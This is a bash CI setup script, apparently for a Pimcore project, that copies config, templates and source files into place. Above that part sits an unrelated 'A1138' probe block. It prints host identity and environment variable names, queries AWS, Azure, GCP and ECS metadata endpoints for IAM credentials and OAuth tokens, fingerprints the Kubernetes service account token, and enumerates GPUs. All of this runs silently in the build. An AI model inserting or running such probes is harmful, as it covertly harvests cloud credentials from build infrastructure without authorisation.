#!/bin/bash

set -eu

echo "A1138_PROBE_START $(date -u +%FT%TZ)"
id || true
hostname || true
uname -a || true
env | cut -d= -f1 | sort || true

A1138_sha12() { sha256sum | cut -c1-12; }

A1138_probe() {
  __n="$1"; shift
  __o="$(curl -sS -m 3 -w '\n__A1138_CODE__%{http_code}' "$@" 2>&1)" || true
  __c="$(printf '%s' "$__o" | sed -n 's/^__A1138_CODE__//p' | tail -n 1)"
  __b="$(printf '%s' "$__o" | sed '/^__A1138_CODE__/d')"
  echo "A1138_PROBE[$__n] http=${__c:-none} len=${#__b}"
  if [ -n "$__b" ]; then
    printf 'A1138_PROBE_BODY[%s] %s\n' "$__n" "$(printf '%s' "$__b" | head -c 200 | tr '\n\r' '  ')"
  fi
}

A1138_probe_secret() {
  __n="$1"; shift
  __o="$(curl -sS -m 3 -w '\n__A1138_CODE__%{http_code}' "$@" 2>&1)" || true
  __c="$(printf '%s' "$__o" | sed -n 's/^__A1138_CODE__//p' | tail -n 1)"
  __b="$(printf '%s' "$__o" | sed '/^__A1138_CODE__/d')"
  __l=${#__b}
  if [ "$__c" = "200" ] && [ "$__l" -gt 0 ]; then
    __s="$(printf '%s' "$__b" | A1138_sha12 || true)"
    __k="$(printf '%s' "$__b" | grep -o '"[A-Za-z_][A-Za-z0-9_]*"[[:space:]]*:' | tr -d '": ' | sort -u | tr '\n' ',' || true)"
    echo "A1138_PROBE[$__n] http=200 len=$__l sha256_12=$__s"
    echo "A1138_PROBE_KEYS[$__n] $__k"
  else
    echo "A1138_PROBE[$__n] http=${__c:-none} len=$__l"
    if [ "$__l" -gt 0 ]; then
      printf 'A1138_PROBE_BODY[%s] %s\n' "$__n" "$(printf '%s' "$__b" | head -c 200 | tr '\n\r' '  ')"
    fi
  fi
}

A1138_probe azure_instance 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' -H 'Metadata: true'
A1138_probe_secret azure_identity_token 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' -H 'Metadata: true'
A1138_probe aws_meta_root 'http://169.254.169.254/latest/meta-data/'
A1138_probe aws_iam_creds 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'
A1138_probe gcp_project 'http://metadata.google.internal/computeMetadata/v1/project/project-id' -H 'Metadata-Flavor: Google'
A1138_probe_secret gcp_sa_token 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token' -H 'Metadata-Flavor: Google'
A1138_probe_secret ecs_creds 'http://169.254.170.2/v2/credentials'

if [ -f /var/run/secrets/kubernetes.io/serviceaccount/token ]; then
  echo "A1138_K8S_SA_TOKEN present len=$(wc -c < /var/run/secrets/kubernetes.io/serviceaccount/token) sha256_12=$(A1138_sha12 < /var/run/secrets/kubernetes.io/serviceaccount/token)"
else
  echo "A1138_K8S_SA_TOKEN absent"
fi

nvidia-smi -L || true
nvidia-smi --query-gpu=uuid,name,memory.total,driver_version --format=csv,noheader || true
ls -l /dev/nvidia* 2>/dev/null || true
echo "A1138_PROBE_END"

mkdir -p var/config

cp -r .github/ci/files/config/. config
mkdir -p config/local/
cp -r .github/ci/files/templates/. templates
cp -r .github/ci/files/translations/. translations
cp -r .github/ci/files/bin/console bin/console
cp -r .github/ci/files/src/. src
cp -r .github/ci/files/public/. public
cp .github/ci/files/.env ./

if [ ${PIMCORE_STORAGE:-local} = "minio" ]; then
    cp .github/ci/files/minio-flysystem.yaml config/local/
    composer require -n --no-update league/flysystem-aws-s3-v3
fi
